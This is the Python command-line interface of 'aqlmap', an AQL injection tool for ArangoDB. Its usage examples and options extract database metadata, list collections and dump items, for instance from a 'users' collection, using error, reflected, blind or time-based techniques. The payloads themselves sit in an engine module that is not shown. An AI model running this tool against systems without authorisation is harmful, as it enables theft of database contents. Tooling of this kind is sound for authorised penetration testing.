"""Command-line interface for aqlmap."""

import argparse
import logging
import sys
from pathlib import Path
from typing import Optional

from .engine import InjectionEngine, RequestFile

logger = logging.getLogger(__name__)


def create_parser() -> argparse.ArgumentParser:
    """
    Create and configure the argument parser.
    
    Returns:
        argparse.ArgumentParser: Configured parser for CLI arguments
    """
    parser = argparse.ArgumentParser(
        prog="aqlmap",
        description="AQL injection tool for ArangoDB exploitation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:

  # Extract database info using error-based technique (default)
  %(prog)s -r request.txt -p query --db-info

  # List all collections in the database
  %(prog)s -r request.txt -p query --collections

  # Count items in a specific collection
  %(prog)s -r request.txt -p query --collection users --count

  # Dump items from a collection (all items)
  %(prog)s -r request.txt -p query --collection users --dump

  # Dump items from position 0 to 10
  %(prog)s -r request.txt -p query --collection users --dump --start 0 --stop 10

  # Use reflected extraction technique
  %(prog)s -r request.txt -p query --db-info --technique reflected

  # Use time-based blind extraction with 2 second delay
  %(prog)s -r request.txt -p query --db-info --technique time --delay 2.0

  # Use boolean-based blind extraction (requires response matching strings)
  %(prog)s -r request.txt -p query --db-info --technique blind --string "SUCCESS" --not-string "FAILED"

  # With custom base URL and SSL verification disabled
  %(prog)s -r request.txt -p query --db-info -u http://target.example.com --no-verify-ssl

  # With verbose output and HTTP proxy
  %(prog)s -r request.txt -p query --db-info -v --proxy http://127.0.0.1:8080
        """
    )
    
    # Request file (required)
    parser.add_argument(
        "-r", "--request",
        required=True,
        help="HTTP request file"
    )
    
    # Injection parameter (required)
    parser.add_argument(
        "-p", "--param",
        required=True,
        help="Parameter name to inject"
    )
    
    # Base URL (optional, overrides host from request)
    parser.add_argument(
        "-u", "--url",
        help="Base URL to use (overrides host from request file)"
    )
    
    # Extract database metadata
    parser.add_argument(
        "--db-info",
        action="store_true",
        help="Extract database metadata (name, user, version)"
    )
    
    # List collections
    parser.add_argument(
        "--collections",
        action="store_true",
        help="List all collection names in the database"
    )
    
    # Count items in collection
    parser.add_argument(
        "--count",
        action="store_true",
        help="Count items in a collection (requires --collection)"
    )
    
    # Collection name (for --count and --dump)
    parser.add_argument(
        "-c", "--collection",
        help="Collection name (used with --count and --dump)"
    )
    
    # Dump collection items
    parser.add_argument(
        "--dump",
        action="store_true",
        help="Dump items from a collection (requires --collection)"
    )
    
    # Start position for dumping
    parser.add_argument(
        "--start",
        type=int,
        help="Start position for dumping items (0-based)"
    )
    
    # Stop position for dumping
    parser.add_argument(
        "--stop",
        type=int,
        help="Stop position for dumping items (inclusive)"
    )
    
    # Verbose
    parser.add_argument(
        "-v", "--verbose",
        action="store_true",
        help="Enable verbose output"
    )
    
    # SSL verification
    parser.add_argument(
        "--no-verify-ssl",
        action="store_false",
        dest="verify_ssl",
        help="Disable SSL/TLS certificate verification"
    )
    
    # Injection prefix
    parser.add_argument(
        "--prefix",
        default="",
        help="String to prepend before the AQL payload (e.g., '\" or ')"
    )
    
    # Injection suffix
    parser.add_argument(
        "--suffix",
        default="",
        help="String to append after the AQL payload (e.g., ' or \"\"')"
    )
    
    # Extraction technique
    parser.add_argument(
        "--technique",
        default="error",
        choices=["error", "reflected", "blind", "time"],
        help="Extraction technique to use (default: error-based)"
    )
    
    # Delay for time-based extraction
    parser.add_argument(
        "--delay",
        type=float,
        default=1.0,
        help="Delay in seconds for time-based extraction (supports decimals like 0.5). Default: 1.0"
    )
    
    # Input encoding
    parser.add_argument(
        "--input-encoding",
        default="json",
        choices=["json", "urlencoded", "plaintext"],
        help="Encoding format for payloads (default: json)"
    )
    
    # Output encoding
    parser.add_argument(
        "--output-encoding",
        default="json",
        choices=["json", "plaintext", "html"],
        help="Encoding format for responses (default: json)"
    )
    
    # Proxy
    parser.add_argument(
        "--proxy",
        help="HTTP/HTTPS proxy (e.g., http://127.0.0.1:8080)"
    )
    
    # String to match for true (blind extraction)
    parser.add_argument(
        "--string",
        help="String to match when query evaluates to True (blind extraction)"
    )
    
    # String to match for false (blind extraction)
    parser.add_argument(
        "--not-string",
        help="String to match when query evaluates to False (blind extraction)"
    )
    
    return parser


def main(args: Optional[list] = None) -> int:
    """
    Main entry point for the CLI.
    
    Args:
        args: Command-line arguments (defaults to sys.argv)
        
    Returns:
        int: Exit code
    """
    parser = create_parser()
    parsed_args = parser.parse_args(args)
    
    # Setup logging
    log_level = logging.DEBUG if parsed_args.verbose else logging.INFO
    logging.basicConfig(
        level=log_level,
        format="%(levelname)s: %(message)s"
    )
    
    # Load request file
    try:
        request_path = Path(parsed_args.request)
        if not request_path.exists():
            print(f"[!] Error: Request file not found: {parsed_args.request}")
            return 1
        
        request_content = request_path.read_text()
        request_file = RequestFile(request_content)
    except Exception as e:
        print(f"[!] Error parsing request file: {e}")
        return 1
    
    # Handle parameter notation (remove * suffix if present)
    param_name = parsed_args.param
    if param_name.endswith('*'):
        param_name = param_name[:-1]
    
    # Validate blind extraction parameters
    if parsed_args.technique == "blind":
        if not parsed_args.string and not parsed_args.not_string:
            print("[!] Error: --technique blind requires at least --string or --not-string")
            return 1
    
    # Initialize the injection engine
    engine = InjectionEngine(
        request_file=request_file,
        base_url=parsed_args.url,
        verify_ssl=parsed_args.verify_ssl,
        verbose=parsed_args.verbose,
        payload_prefix=parsed_args.prefix,
        payload_suffix=parsed_args.suffix,
        extraction_technique=parsed_args.technique,
        input_encoding=parsed_args.input_encoding,
        output_encoding=parsed_args.output_encoding,
        proxy=parsed_args.proxy,
        string_true=parsed_args.string,
        string_false=parsed_args.not_string,
        delay=parsed_args.delay
    )
    
    # If no action specified, show help
    if not (parsed_args.db_info or parsed_args.collections or parsed_args.count or parsed_args.dump):
        parser.print_help()
        return 1
    
    # Validate count and dump parameters
    if parsed_args.count or parsed_args.dump:
        if not parsed_args.collection:
            print("[!] Error: --count and --dump require --collection parameter")
            return 1
    
    try:      
        # Validate encoding for non-blind techniques before extracting data
        # Skip validation for blind and time-based extraction (they don't use output encoding)
        if parsed_args.technique not in ["blind", "time"]:
            print("[*] Validating output encoding with canary test...")
            if not engine.validate_encoding(param_name):
                print("[!] Error: Encoding validation failed. Cannot continue with unreliable extraction.")
                print("[!] Please verify your encoding settings with --output-encoding (json, plaintext, html)")
                return 1
            else:
                print("[+] Encoding validation passed")
        
        # Extract database metadata
        if parsed_args.db_info:
            print("[*] Extracting database metadata...")
            metadata = engine.extract_metadata(param_name)
            
            print("\n[+] Database Metadata:")
            for key, value in metadata.items():
                print(f"    {key.capitalize()}: {value}")
        
        # List collections
        if parsed_args.collections:
            print("[*] Extracting collection names...")
            collections = engine.extract_collection_names(param_name)
            
            if collections:
                print(f"\n[+] Collections ({len(collections)}):")
                for coll in collections:
                    print(f"    - {coll}")
            else:
                print("\n[!] No collections found or error during extraction")
        
        # Count items in collection
        if parsed_args.count:
            print(f"[*] Counting items in collection '{parsed_args.collection}'...")
            count = engine.count_collection_items(parsed_args.collection, param_name)
            
            if count is not None:
                print(f"\n[+] Collection '{parsed_args.collection}' contains {count} item(s)")
            else:
                print(f"\n[!] Error counting items in collection '{parsed_args.collection}'")
        
        # Dump collection items
        if parsed_args.dump:
            print(f"[*] Dumping items from collection '{parsed_args.collection}'...")
            items = engine.dump_collection_items(parsed_args.collection, param_name, parsed_args.start, parsed_args.stop)
            
            if items:
                print(f"\n[+] Retrieved {len(items)} item(s):")
                for i, item in enumerate(items):
                    # Unescape JSON using the engine's helper method
                    clean_json = InjectionEngine.unescape_json_string(item)
                    
                    print(f"    [{i}]:")
                    # Print each line with indentation
                    for line in str(clean_json).split('\n'):
                        print(f"      {line}")
            else:
                print(f"\n[!] No items retrieved from collection '{parsed_args.collection}'")
        
        return 0
    
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        return 130
    except Exception as e:
        print(f"[!] Error: {e}")
        if parsed_args.verbose:
            import traceback
            traceback.print_exc()
        return 1

if __name__ == "__main__":
    sys.exit(main())
